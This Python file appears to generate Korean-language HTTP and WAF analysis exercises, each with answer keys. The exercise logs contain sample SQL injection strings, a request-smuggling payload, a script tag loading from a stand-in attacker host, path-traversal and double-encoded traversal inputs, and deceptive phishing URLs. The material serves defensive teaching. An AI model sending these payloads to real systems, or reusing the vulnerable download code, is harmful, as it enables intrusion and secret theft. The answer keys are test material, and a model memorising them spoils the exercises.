"""Sixth practical batch: HTTP basics applied to real material (W01-W05).
Path, encoding and framing results follow NGINX 1.24 and Python 3."""
from pathlib import PurePosixPath
from unicodedata import normalize
from urllib.parse import quote, unquote, unquote_plus, urljoin, urlsplit

T="\n".join

def methods():
    return T(["[같은 쇼핑몰의 요청과 처리 함수가 하는 일]","A  GET  /products?sort=price            상품 목록을 읽어 돌려줌","B  POST /products/search  {\"q\":\"키보드\"}   조건이 길어 본문으로 받음. 상품을 찾아 돌려줌","C  GET  /newsletter/unsubscribe?m=4410  4410번 회원의 수신을 바로 해지함","D  POST /orders  {\"item\":77,\"qty\":1}      주문을 새로 만듦","","[관제원의 규칙]","\"GET은 읽기만 하므로 검사하지 않고, POST는 위험하므로 모두 경보를 올린다.\""]),{}

def statuses():
    return T(["[문서 API의 응답. 88번은 kim의 비공개 문서, 11번은 kim이 lee에게 읽기만 허용한 문서, 9999번은 없는 문서]","r1  토큰 없음        GET    /docs/11    401  WWW-Authenticate: Bearer","r2  lee, 만료된 토큰  GET    /docs/11    403  {\"error\":\"token expired\"}","r3  lee              DELETE /docs/11    403  {\"error\":\"read only\"}","r4  lee              GET    /docs/88    404  {\"error\":\"not found\"}","r5  lee              GET    /docs/9999  404  {\"error\":\"not found\"}","r6  lee              DELETE /docs/88    403  {\"error\":\"not owner\"}","r7  lee              DELETE /docs/9999  404  {\"error\":\"not found\"}","r8  kim              GET    /docs/88    200","","[회사 정책]","권한이 없는 사람에게는 문서가 있는지도 알리지 않는다."]),dict(wrong="r2",leak="r6")

APPROVALS=[("A-101",1200000,"MailGuard-LinkScan"),("A-102",8400000,"MailGuard-LinkScan"),("A-103",300000,"Chrome"),("A-104",560000,"ChatPreview")]
def approve_links():
    log=["09:00:01 메일 발송 A-101, A-102, A-103 (받는 사람 yoon)","09:00:03 198.51.100.50 GET /approve?id=A-101&t=k1 200 ua=MailGuard-LinkScan","09:00:03 198.51.100.50 GET /approve?id=A-102&t=k2 200 ua=MailGuard-LinkScan","09:00:04 198.51.100.50 GET /approve?id=A-103&t=k3 503 ua=MailGuard-LinkScan","09:12:40 메신저에 yoon이 A-104 승인 링크를 붙여 팀장에게 전달","09:12:41 198.51.100.77 GET /approve?id=A-104&t=k4 200 ua=ChatPreview","09:20:15 192.0.2.21 GET /approve?id=A-101&t=k1 200 ua=Chrome (화면: 이미 승인됨)","09:21:02 192.0.2.21 GET /approve?id=A-102&t=k2 200 ua=Chrome (화면: 이미 승인됨)","09:23:30 192.0.2.21 GET /approve?id=A-103&t=k3 200 ua=Chrome (화면: 승인 완료)","09:25:10 헬프데스크 접수: yoon \"A-102는 금액이 이상해 반려하려 했는데 이미 승인됐다고 나온다\""]
    audit=["09:00:03 A-101 1,200,000원 approved by=yoon","09:00:03 A-102 8,400,000원 approved by=yoon","09:12:41 A-104 560,000원 approved by=yoon","09:23:30 A-103 300,000원 approved by=yoon"]
    return T(["[접근 로그와 업무 기록 12/22]",*log,"","[지출 승인 감사 로그]",*audit,"","[자료]","- /approve는 링크의 t 값이 맞으면 로그인 없이 바로 승인하고, by에는 메일을 받은 사람을 적음","- MailGuard는 회사 메일 보안 장비로, 도착한 메일의 링크를 미리 열어 검사","- ChatPreview는 메신저가 링크의 미리보기를 만들 때 쓰는 프로그램","- 지급은 매일 17:00에 한꺼번에 실행","","[개발팀 의견]","\"GET은 안전한 메서드라 서버 상태를 바꾸지 않습니다. 감사 로그에 by=yoon이 있으니 본인이 승인한 것입니다.\""]),dict(auto=sum(a for _,a,u in APPROVALS if u!="Chrome"))

def attack_outcomes():
    rows=["s1  GET /search?q=keyboard                    WAF ALLOW            200   9,310바이트","s2  GET /search?q=zzxq                        WAF ALLOW            200   5,127바이트 (결과 없음 화면)","s3  GET /search?q=keyboard'                   WAF ALLOW            500     166바이트","s4  GET /search?q=keyboard' and '1'='1        WAF ALLOW(SQLi 탐지)  200   9,310바이트","s5  GET /search?q=keyboard' and '1'='2        WAF ALLOW(SQLi 탐지)  200   5,127바이트","s6  GET /item?id=7 union select 1,2           WAF BLOCK            403     118바이트","s7  POST /login  user=admin'--&pw=x           WAF ALLOW(SQLi 탐지)  302   Location: /admin, Set-Cookie: sid=...","s8  GET /report?id=3 and 1=1                  WAF ALLOW(SQLi 탐지)  200   2,040바이트","s9  GET /report?id=3 and 1=2                  WAF ALLOW(SQLi 탐지)  200   2,040바이트"]
    db=["s4  select id, name from items where category = 'keyboard' and '1'='1'","s5  select id, name from items where category = 'keyboard' and '1'='2'","s7  select id, role from users where name = 'admin'--' and pw_hash = '...'  -> 1행","s8  select body from reports where id = $1  [3]","s9  select body from reports where id = $1  [3]"]
    return T(["[같은 주소가 보낸 요청. WAF 조치, 응답 상태, 본문 크기]",*rows,"","[DB 로그. 대괄호는 바인딩된 값]",*db,"","[자료]","- /report?id=3의 정상 응답은 2,040바이트","- 로그인에 실패하면 200과 로그인 화면을 돌려줌","","[자동 보고서]","\"200은 공격 성공, 그 밖은 실패로 집계했습니다. 성공 4건: s4, s5, s8, s9\""]),dict(ok=["s4","s5","s7"],fail=["s8","s9","s6"])

def retries():
    ops=[("PUT /stock/A  {\"qty\":7}","A의 재고를 7로 정함"),("PATCH /stock/B  {\"add\":-3}","B의 재고에서 3을 뺌"),("DELETE /carts/9","장바구니 9번을 지움"),("POST /orders  {\"item\":\"A\"}","주문을 새로 만듦"),("GET /stock/A","A의 재고를 읽음")]
    return T(["[모바일 앱이 보낸 요청. 다섯 건 모두 첫 응답이 시간 초과되어 앱이 같은 요청을 한 번 더 보냈고, 서버는 두 번 모두 처리함]",*[f"{i}  {a:<30} {b}" for i,(a,b) in enumerate(ops,1)],"","[처리 전 상태]","재고 A=10, B=10. 장바구니 9번 있음. 주문 0건","","[개발자 질문]","\"안전한 메서드만 다시 보내면 되는 건가요, 멱등한 메서드도 되는 건가요? 1번은 재고를 바꾸는데 다시 보내도 되나요?\""]),dict(A=7,B=4,orders=2)

def messages():
    return T(["[캡처한 HTTP/1.1 메시지. 줄 끝의 CRLF는 ⏎로 표시]","M1","POST /memo HTTP/1.1⏎","Host: www.example.invalid⏎","Content-Length: 11⏎","⏎","hello world","","M2","GET /memo/7 HTTP/1.1⏎","Host: www.example.invalid⏎","⏎","","M3 (HEAD /manual.pdf 요청에 대한 응답)","HTTP/1.1 200 OK⏎","Content-Length: 5120⏎","⏎","","M4 (DELETE /memo/7 요청에 대한 응답)","HTTP/1.1 204 No Content⏎","⏎","","M5 (GET /memo/8 요청에 대한 응답)","HTTP/1.1 200 OK⏎","Transfer-Encoding: chunked⏎","⏎","5⏎","hello⏎","6⏎"," world⏎","0⏎","⏎","","[신입 관제원의 질문]","\"M3은 5,120바이트가 온다고 했는데 본문이 없습니다. 유실된 건가요?\""]),dict(chunk=11)

def boundary():
    return T(["[프록시가 백엔드로 보낸 바이트. 한 연결에 두 요청이 이어짐. CRLF는 ⏎로 표시]","POST /feedback HTTP/1.1⏎","Host: www.example.invalid⏎","Content-Length: 6⏎","Transfer-Encoding: chunked⏎","⏎","0⏎","⏎","GPOST /login HTTP/1.1⏎","Host: www.example.invalid⏎","Content-Length: 21⏎","⏎","user=kim&pw=(생략)","","[프록시 로그]","conn=31 POST /feedback 200 (이용자 198.51.100.66)","conn=31 POST /login 405 (이용자 kim)","","[백엔드 로그]","conn=31 POST /feedback 200","conn=31 GPOST /login 405 Method Not Allowed"]),dict(body="0\r\n\r\nG")

BODIES=[("b1",1000,1000,1000,"/comments","저장됨"),("b2",1000,400,400,"/comments","400, 이용자가 연결을 끊음"),("b3",20000,20000,8192,"/comments","저장됨"),("b4",8192,8192,8192,"/comments","저장됨"),("b5",50000,50000,8192,"/upload","저장됨, 백신 검사 통과")]
def oversize():
    return T(["[요청마다 선언한 길이, 서버가 받은 길이, WAF가 검사한 길이, 로그에 남은 길이(바이트)]","id  경로        Content-Length  받음    검사    기록  앱 결과",*[f"{i}  {p:<10}  {c:>13,}  {r:>6,}  {n:>6,}  100   {x}" for i,c,r,n,p,x in BODIES],"","[WAF 설정]","본문 검사 한도 8,192바이트, 한도 초과 시 앞부분만 검사하고 계속 진행(CONTINUE), 로그에는 본문 앞 100바이트만 저장","","[앱의 저장 기록]","b3  댓글 본문 20,000자. 12,480번째 글자부터 <script src=//t.attacker.invalid/a.js>","","[자료]","- 댓글은 화면에서 500자까지만 쓸 수 있으나 서버는 길이를 확인하지 않음","","[관제원 의견]","\"다섯 건 모두 본문이 100바이트만 남았으니 나머지는 전송되지 않은 것입니다. WAF가 탐지하지 않았으니 모두 안전합니다.\""]),dict(unseen={i:r-n for i,c,r,n,_,_ in BODIES if r>n})

def versions():
    return T(["[같은 화면을 세 환경에서 연 기록]","K1  TCP 443  \"GET / HTTP/1.1\\r\\nHost: www.example.invalid\\r\\n...\"  동시에 6개 연결을 열어 파일을 받음","K2  TCP 443  프레임 HEADERS(stream=1) DATA(stream=1) HEADERS(stream=3) DATA(stream=3) DATA(stream=1)  연결 1개","K3  UDP 443  QUIC 패킷, 스트림 0과 4와 8에 나누어 전송  연결 1개","","[시험 1] 전송 중 패킷 하나를 일부러 버림. 버린 패킷에는 그림 a.png의 일부만 들어 있음","[시험 2] 회사 방화벽이 나가는 UDP 443을 막음","","[네트워크팀 의견]","\"HTTP/2와 HTTP/3은 둘 다 연결 하나에 여러 요청을 섞으니 패킷이 빠졌을 때의 결과도 같습니다. 그리고 UDP를 막으면 HTTP/3 사이트는 열리지 않습니다.\""]),{}

def streams():
    edge=["10:00:01.10 conn=c1 stream=1 GET /        rid=r01","10:00:01.12 conn=c1 stream=3 GET /app.js  rid=r02","10:00:01.12 conn=c2 stream=1 GET /        rid=r03","10:00:01.15 conn=c1 stream=5 GET /me      rid=r04","10:00:02.40 conn=c2 stream=3 POST /orders rid=r05","10:00:03.00 conn=c7 stream=1 GET /search?q=a  RST_STREAM(CANCEL)","10:00:03.00 conn=c7 stream=3 GET /search?q=a  RST_STREAM(CANCEL)","...  같은 요청과 취소가 이어짐","10:00:05.00 conn=c7 stream=1999 GET /search?q=a  RST_STREAM(CANCEL)"]
    back=["10:00:01.11 proxy_conn=p4 stream=1 GET /        rid=r03","10:00:01.13 proxy_conn=p4 stream=3 GET /        rid=r01","10:00:01.16 proxy_conn=p4 stream=5 GET /me      rid=r04","10:00:02.41 proxy_conn=p5 stream=1 POST /orders rid=r05","10:00:03.00~05.00 GET /search?q=a 1,000건 처리 시작, CPU 97%"]
    return T(["[엣지 로그(이용자와 엣지 사이, HTTP/2)]",*edge,"","[백엔드 로그(엣지와 백엔드 사이, HTTP/2)]",*back,"","[설정]","연결당 동시 스트림 한도 128. /app.js는 엣지에 저장된 파일이라 백엔드로 가지 않음","","[분석가 의견]","\"stream=1인 기록이 다섯 군데 있으니 같은 요청이 다섯 번 기록된 것입니다. c7은 동시 스트림이 한도를 넘지 않았으니 정상입니다.\""]),dict(count=(1999+1)//2)

def downgrade():
    return T(["[엣지 로그. HTTP/2로 받은 요청과 백엔드로 보낸 방식]","11:30:01.0 rid=h1 stream=1  POST /feedback  content-length: 12, DATA 합계 12바이트  -> HTTP/1.1로 변환, conn=b9","11:30:05.2 rid=h2 stream=5  POST /feedback  content-length: 0, DATA 합계 58바이트   -> HTTP/1.1로 변환, conn=b9","11:30:05.9 rid=h3 stream=1  GET /me  (이용자 seo)                                 -> HTTP/1.1로 변환, conn=b9","11:30:09.4 rid=h4 stream=3  GET /  헤더 x-note 값에 CR, LF 문자가 들어 있음          -> 400, 전달하지 않음","","[백엔드 로그(HTTP/1.1). conn=b9는 엣지 전용 연결]","11:30:01.0 POST /feedback   200  rid=h1","11:30:05.2 POST /feedback   200  rid=h2","11:30:05.2 GET /admin/users 200  4,120바이트  rid 헤더 없음","11:30:05.9 GET /me          200  388바이트  rid=h3","","[엣지가 이용자에게 돌려준 응답]","rid=h2  200  2바이트","rid=h3  200  4,120바이트","","[자료]","- 엣지는 /admin/* 요청을 외부에서 403으로 막음","- 백엔드는 요청 순서대로 응답하고 엣지는 순서대로 이용자에게 전달","","[담당자 의견]","\"앞은 HTTP/2, 뒤는 HTTP/1.1이라 기록이 다르게 보이는 것뿐입니다. 정상 변환입니다.\""]),dict(victim="h3",bytes=4120)

URLS=["https://www.example.invalid@203.0.113.9/login","https://www.example.invalid.login.attacker.invalid/","https://attacker.invalid/https://www.example.invalid/","https://www.example.invalid:8443/a?next=https://attacker.invalid#top","https://attacker.invalid#www.example.invalid/login"]
def url_parts():
    return T(["[직원들이 신고한 메일의 링크. 회사의 진짜 주소는 https://www.example.invalid]",*[f"L{i}  {u}" for i,u in enumerate(URLS,1)],"","[직원 교육 자료의 문장]","\"링크에 www.example.invalid가 들어 있으면 우리 회사 주소이므로 안전합니다.\""]),dict(hosts=[urlsplit(u).hostname for u in URLS])

def path_rule():
    log=[("/admin?next=/public","403","-"),("/public?next=/admin","200","공지 화면, next=/admin"),("/%61dmin","403","-"),("/public/..%2fadmin","403","-"),("//admin","403","-"),("/Admin","200","관리자 화면"),("/x%2fadmin","200","없는 주소 안내 화면"),("/public?page=/Admin","200","공지 화면, page=/Admin")]
    return T(["[NGINX 설정]","location /admin { return 403; }","location / { proxy_pass http://app; }","","[요청과 결과. 마지막은 앱이 보여준 화면]",*[f"q{i}  GET {p:<24} {s}  {x}" for i,(p,s,x) in enumerate(log,1)],"","[자료]","- 앱의 라우터는 대소문자를 구분하지 않음","- NGINX의 location은 퍼센트 인코딩을 풀고 경로를 정리한 뒤 비교하며, 물음표 뒤는 비교하지 않음","","[담당자 의견]","\"200이 나온 네 건 모두 주소에 admin이 들어 있으므로 우회된 것입니다. 물음표 뒤까지 admin을 막는 규칙을 추가하겠습니다.\""]),dict(bypass="q6")

REFS=["install.html","../v1/guide.html","/pricing","?lang=en","//cdn.example.invalid/a.js","../../../../etc/passwd"]
BASE="https://docs.example.invalid/manual/v2/guide.html?lang=ko"
def references():
    return T([f"[문서 화면의 주소] {BASE}","","[화면 안의 링크]",*[f"n{i}  {r}" for i,r in enumerate(REFS,1)],"","[파일 서버의 NGINX 설정]","location /static { alias /srv/static/; }","","[접근 로그]","GET /static/a.css         200  /srv/static/a.css","GET /static/../config.yml 404  정리된 경로 /config.yml, 이 location에 해당하지 않음","GET /static../config.yml  200  42바이트. /srv/config.yml의 크기와 같음","","[개발자 의견]","\"n6은 ../가 네 번이라 서버의 /etc/passwd를 읽습니다. 반대로 /static../은 폴더 이름이 이상할 뿐 위험하지 않습니다.\""]),dict(resolved=[urljoin(BASE,r) for r in REFS])

def percent():
    return T(["[NGINX가 받은 원본 주소와 해석한 값]","e1  /files/100%25.txt      경로 /files/100%.txt","e2  /files/a%2Fb.txt       경로 /files/a/b.txt","e3  /files/%EA%B0%80.txt   경로 /files/가.txt","e4  /search?q=a+b%20c      쿼리 q=a+b%20c 그대로. 앱이 푼 값은 \"a b c\"","e5  /files/%zz.txt         400 Bad Request","e6  /files/100%.txt        400 Bad Request","","[자료]","- 저장소에는 100%.txt, 가.txt, 그리고 이름에 빗금이 든 a/b.txt가 있음. 마지막 파일은 폴더 a의 b.txt가 아님","","[관제원의 규칙]","\"주소에 %가 있으면 공격으로 보고 경보를 올린다.\""]),{}

WORDS={"가격":"가격","배송":"배송"}
def charset():
    u,e=quote("가격"),quote("가격".encode("euc-kr")); b=quote("배송".encode("euc-kr"))
    return T(["[검색 로그. 앱은 모든 검색어를 UTF-8로 풀어 찾음]",f"k1  새 앱        q={u}    화면에 보인 검색어 \"가격\"     결과 52건",f"k2  옛 단말기     q={e}        화면에 보인 검색어 \"����\"     결과 0건",f"k3  옛 단말기     q={b}        화면에 보인 검색어 \"{unquote(b)}\"       결과 0건","","[글자와 바이트]","글자  UTF-8       EUC-KR","가    EA B0 80    B0 A1","격    EA B2 A9    B0 DD","배    EB B0 B0    B9 E8","송    EC 86 A1    BC DB","","[WAF 화면의 k2]",f"q={unquote(e,'latin-1')}","","[관제원 의견]","\"k2와 k3은 글자가 깨져 있으니 WAF를 피하려고 이상한 값을 넣은 공격입니다.\""]),dict(words=["가격","배송"])

def normalized():
    full="\uff1cb\uff1e"
    rows=[("w1","q=%62ook","book","book"),("w2","q=a%2Bb","a+b","a+b"),("w3","q=a+b","a b","a b"),("w4","q=%3Cb%3E","<b>","(전달 안 됨)"),("w5","q="+quote(full),full,normalize("NFKC",full))]
    return T(["[요청 원본, WAF가 검사한 값, 앱이 화면에 쓴 값]","id  원본                         WAF 검사값   WAF 조치  앱의 값",*[f"{i}  {r:<28} {w:<10} {'BLOCK' if i=='w4' else 'ALLOW'}     {a}" for i,r,w,a in rows],"","[WAF 규칙]","퍼센트 인코딩을 한 번 풀고 +를 빈칸으로 바꾼 뒤, < 문자(U+003C)가 있으면 차단","","[search.py]","q = unicodedata.normalize(\"NFKC\", request.args[\"q\"])   # 전각과 반각 검색어를 같게 취급","return f\"<p>{q} 검색 결과</p>\"","","[자료]","- w5의 WAF 검사값에 있는 ＜는 전각 문자 U+FF1C","","[분석가 의견]","\"원본과 검사값이 다른 요청은 모두 WAF를 속이려는 공격이고, WAF가 정규화해 검사하므로 ALLOW는 안전합니다.\""]),dict(diff="w5")

FILES=["report.pdf","10%20off.pdf"]
def served(raw):
    """Framework decodes once, the code decodes again; returns the path opened under /srv/files."""
    name=unquote(unquote(raw)); return str(PurePosixPath("/srv/files")/name)
def double_decode():
    raws=["report.pdf","..%2f..%2fetc%2fapp.yml","..%252f..%252fetc%252fapp.yml","..%25252f..%25252fetc%25252fapp.yml","10%2520off.pdf"]
    waf=[unquote(r) for r in raws]; act=["ALLOW","BLOCK","ALLOW","ALLOW","ALLOW"]; res=["성공, 88,120바이트","-","성공, 1,310바이트","ENOENT","ENOENT"]
    return T(["[다운로드 요청. 원본 name 값, WAF가 한 번 풀어 검사한 값, 조치]",*[f"d{i}  name={r:<38} {w:<34} {a}" for i,(r,w,a) in enumerate(zip(raws,waf,act),1)],"","[호스트 감사 로그. 앱이 연 파일]",*[f"d{i}  open {served(r)}  {x}" for i,(r,x) in enumerate(zip(raws,res),1) if x!="-"],"","[download.py]","name = request.args[\"name\"]              # 프레임워크가 이미 한 번 풀어 줌","path = \"/srv/files/\" + unquote(name)     # 예전 앱이 두 번 인코딩해 보내던 때의 코드","return send_file(path)","","[자료]","- /srv/files에는 report.pdf와 10%20off.pdf(이름에 퍼센트 기호가 들어 있음)가 있음","- /etc/app.yml은 1,310바이트이며 결제 대행사의 비밀 키를 담고 있음","- d5는 상품팀 직원의 요청으로, 파일이 열리지 않는다고 신고","","[운영팀 계획]","\"WAF가 두 번 풀어 검사하게 바꾸면 끝납니다. d5는 파일 이름이 잘못된 것이라 이름을 바꾸면 됩니다.\""]),dict(leak="d3",opened=[served(r) for r in raws])

def build():
    f=dict(zip(["W01-001","W01-002","W01-003","W01-004","W01-005","W02-001","W02-002","W02-003","W03-001","W03-002","W03-003","W04-001","W04-002","W04-003","W05-001","W05-002","W05-003","W05-004"],
        [methods,statuses,approve_links,attack_outcomes,retries,messages,boundary,oversize,versions,streams,downgrade,url_parts,path_rule,references,percent,charset,normalized,double_decode]))
    return {"WAF-"+k:v() for k,v in f.items()}
